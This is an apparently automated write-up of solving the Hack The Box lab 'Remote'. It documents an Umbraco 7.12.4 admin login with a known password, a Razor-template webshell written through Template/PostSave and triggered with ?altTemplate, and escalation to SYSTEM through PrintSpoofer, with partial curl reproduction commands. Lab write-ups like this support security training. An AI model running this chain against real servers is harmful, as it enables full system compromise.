# Remote (HTB machine 234)

- **Difficulty** 45 (Easy), Windows
- **Started** 2026-11-27T12:53:21Z, IP `10.129.230.172`
- **ArTeX task** 134
- **User flag** `ab9971860cb10c16b7c0e748dee92e4f` — accepted
- **Root flag** `e37470b6271e37fdca972ff5af6d368b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 224 blobs referencing `10.129.230.172`.
- ArTeX task `134`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Authenticated RCE in Umbraco 7.12.4 backoffice via Template/PostSave Razor write + ?altTemplate rendering (finding #267, `rce`)
  - **high** — Umbraco backoffice authentication with weak/known administrator credentials (admin@htb.local:baconandcheese) (finding #268, `weak-credentials`)
  - **critical** — SeImpersonatePrivilege to SYSTEM via PrintSpoofer on IIS app pool (root.txt read) (finding #269, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: http://10.129.230.172 (HTB "Remote", Windows / IIS) (finding #267)
- Product: Umbraco CMS 7.12.4 (ASP.NET Web Forms/MVC, backoffice AngularJS) (finding #267)
- Write primitive: POST /umbraco/backoffice/UmbracoApi/Template/PostSave (finding #267)
- Execution primitive: GET /?altTemplate=<alias> (any published node path) (finding #267)
- Result artifact: /Views/<alias>.cshtml on disk + Umbraco template record (id 1149, alias shell1713) (finding #267)
- Credential used: admin@htb.local / baconandcheese (Umbraco user id 0, type admin, all 7 sections) (finding #267)
- Not affected here: CodeFile/PostSaveCodeFile (endpoint absent: 404 "No HTTP resource was found") (finding #267)
- Asset: 10.129.230.172 port 80/tcp — IIS site serving Umbraco 7.12.4 (assets 1867, 1865). (finding #268)
- Endpoint: POST /umbraco/backoffice/UmbracoApi/Authentication/PostLogin (JSON body {"Username","Password"}). (finding #268)
- Affected account: admin@htb.local (id 0, display name admin), user groups admin, sensitiveData. (finding #268)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #267 (critical, `rce`) — Authenticated RCE in Umbraco 7.12.4 backoffice via Template/PostSave Razor write + ?altTemplate rendering**
- **Attack path:** The Umbraco 7.12.4 backoffice on http://10.129.230.172 exposes an authenticated template-editing API (/umbraco/backoffice/UmbracoApi/Template/PostSave) that writes arbitrary Razor source into /Views/<alias>.cshtml, and the public front-end renders any template by alias through the ?altTemplate=<alias> query parameter. Together these give any backoffice admin a persistent, remotely triggered ASP.NET Razor webshell that executes OS commands as iis apppool\defaultapppool — demonstrated live by reading C:\Users\Public\Desktop\user.txt.
- **Reproduction / commands:** (1) Authenticate and capture cookies curl -s -D hdr.txt -c cj.txt --noproxy '*' \ http://10.129.230.172/umbraco/backoffice/UmbracoApi/Authentication/PostLogin Expect 200, Set-Cookie: <redacted><redacted>; UMB_UCONTEXT=..., body … (2) Write a Razor template (XSRF header must equal the UMB-XSRF-TOKEN cookie value) TOK=$(awk '$6=="UMB-XSRF-TOKEN"{print $7}' cj.txt) cat > tpl_body.json <<'JSON' curl -s --noproxy '*' -b cj.txt -H 'Content-Type: application/json' \ … (3) Trigger execution (unauthenticated) curl -s --noproxy '*' 'http://10.129.230.172/?altTemplate=shell1713' Expect 200 with body SHELL1713OK (13 bytes). (4) Collect command output (unauthenticated) curl -s --noproxy '*' 'http://10.129.230.172/o1713.txt'

**Finding #268 (high, `weak-credentials`) — Umbraco backoffice authentication with weak/known administrator credentials (admin@htb.local:baconandcheese)**
- **Attack path:** The internet-facing Umbraco 7.12.4 backoffice on http://10.129.230.172 (IIS, MachineName REMOTE) accepts the weak/known credential admin@htb.local / baconandcheese at POST /umbraco/backoffice/UmbracoApi/Authentication/PostLogin and returns a full administrator session (userType=admin, groups admin and sensitiveData). That session was then accepted by the authenticated backoffice API and used to obtain code execution through the Razor template engine (tracked separately as finding #267).
- **Reproduction / commands:** (1) Request the login endpoint with the known credential (a self-generated XSRF value is accepted; a fresh one from GET /umbraco/ also works): curl -s -i --noproxy '*' --max-time 15 \ http://10.129.230.172/umbraco/backoffice/UmbracoApi/Authentication/PostLogin (2) Confirm HTTP/1.1 200 OK, Set-Cookie: <redacted> and a body containing "userType":"admin" and "userGroups":["admin","sensitiveData"]. (3) Prove the session is real by calling an authenticated backoffice API with the cookie jar (and the returned XSRF token in the header): TOK=$(awk '$6=="UMB-XSRF-TOKEN"{print $7}' cj.txt) curl -s -i --noproxy '*' -b cj.txt -H "X-UMB-XSRF-TOKEN: <redacted>" \ … (4) Negative control: repeat step 1 with administrator, admin, alex (same password) → 400 Bad Request with empty body.

**Finding #269 (critical, `privilege-escalation`) — SeImpersonatePrivilege to SYSTEM via PrintSpoofer on IIS app pool (root.txt read)**
- **Attack path:** The worker process that serves the Umbraco 7.12.4 site on 10.129.230.172:80 runs as the IIS application-pool identity (iis apppool\defaultapppool) and is granted SeImpersonatePrivilege (state: Enabled). Because an attacker with code execution in that process (the Razor-template RCE of finding #267) can therefore impersonate any client token, the unpatched PrintSpoofer technique was used to obtain a nt authority\system child process and read C:\Users\Administrator\Desktop\root.txt (<hex omitted>). This finding is the privilege-escalation stage that turns the app-pool foothold into full machine compromise; it is not a duplicate of finding #267 (the Razor-template RCE used as the delivery …
- **Reproduction / commands:** (1) Verify the privilege — with any code execution as the app-pool identity (here the Razor template shell1713 from finding #267), run whoami /priv; confirm SeImpersonatePrivilege ... Enabled and group BUILTIN\IIS_IUSRS. (2) Obtain PrintSpoofer64 v1.0 locally: curl -sL --max-time 25 -o ps.exe \ https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe # 27,136 bytes, PE32+ executable (console) x86-64 (3) Authenticate to the backoffice (credentials from finding #268) and capture the session cookie + XSRF token: <redacted> -s -c cj.txt -b cj.txt --noproxy '*' http://10.129.230.172/umbraco/ -o /dev/null TOK=$(awk '$6=="UMB-XSRF-TOKEN"{print $7}' cj.txt) curl -s -b cj.txt … (4) Write the escalation payload as Razor template id 1149 / alias shell1713 via Template/PostSave (the documented PostSaveTemplate returns 404). The template body is given in the PoC section; POST it as a bare template object (wrapping it in {"template":{...}} returns …

### Privilege escalation

- **Finding #268 (high) — Umbraco backoffice authentication with weak/known administrator credentials (admin@htb.local:baconandcheese):** The internet-facing Umbraco 7.12.4 backoffice on http://10.129.230.172 (IIS, MachineName REMOTE) accepts the weak/known credential admin@htb.local / baconandcheese at POST /umbraco/backoffice/UmbracoApi/Authentication/PostLogin and returns a full administrator session (userType=admin, groups admin and sensitiveData). That session was then accepted by the authenticated backoffice API and used to obtain code execution through the Razor template engine (tracked separately as …
- **Finding #269 (critical) — SeImpersonatePrivilege to SYSTEM via PrintSpoofer on IIS app pool (root.txt read):** The worker process that serves the Umbraco 7.12.4 site on 10.129.230.172:80 runs as the IIS application-pool identity (iis apppool\defaultapppool) and is granted SeImpersonatePrivilege (state: Enabled). Because an attacker with code execution in that process (the Razor-template RCE of finding #267) can therefore impersonate any client token, the unpatched PrintSpoofer technique was used to obtain a nt authority\system child process and read …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 234).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=134` has status `done`, completed `2026-11-27T13:09:03.293596+00:00`.
- Findings recorded for this task: 3 (finding IDs #267, #268, #269).
- Measured impact recorded in finding reports: #267: Executed live against 10.129.230.172 on 2026-11-27: 1 of 1 template payloads compiled and executed on the first attempt after the expected CodeFile/PostSaveCodeFile path returned 404 (4 endpoint-probe variants tried: CodeFile/PostSaveCodeFile, CodeFile/GetByPath ×2 … | #268: 1 of 4 credential variants tested in a single automated loop returned HTTP/1.1 200 OK with an admin session (admin@htb.local:baconandcheese); 3 of 4 (administrator, admin, alex, all with the same password) returned 400 Bad Request with an empty body — so the 200 is bound to that …

### Source references

- Queue entry: `notes/queue.json` (id 234, slug `remote-234`, state `solved`, retired `true`).
- Task record: `data/tasks/134/` (89 files; task name `HTB Remote (10.129.230.172)`).
- Local ARTEX task DB findings: #267, #268, #269.
- Captured transcripts: `data/transcripts/conv-268.jsonl`, `data/transcripts/conv-269.jsonl`, `data/transcripts/conv-270.jsonl`, `data/transcripts/exp134-planner.jsonl`, `data/transcripts/exp134-worker-i1708.jsonl`, `data/transcripts/exp134-worker-i1713.jsonl`, `data/transcripts/exp134-worker-i1714.jsonl`, `data/transcripts/exp134-worker-i1715.jsonl`, `data/transcripts/exp134-worker-i1724.jsonl`, `data/transcripts/exp134-worker-i1726.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 224 blobs referencing `10.129.230.172`.
- Historical ARTEX run log: `.work/logs/box-234.log` (main checkout).
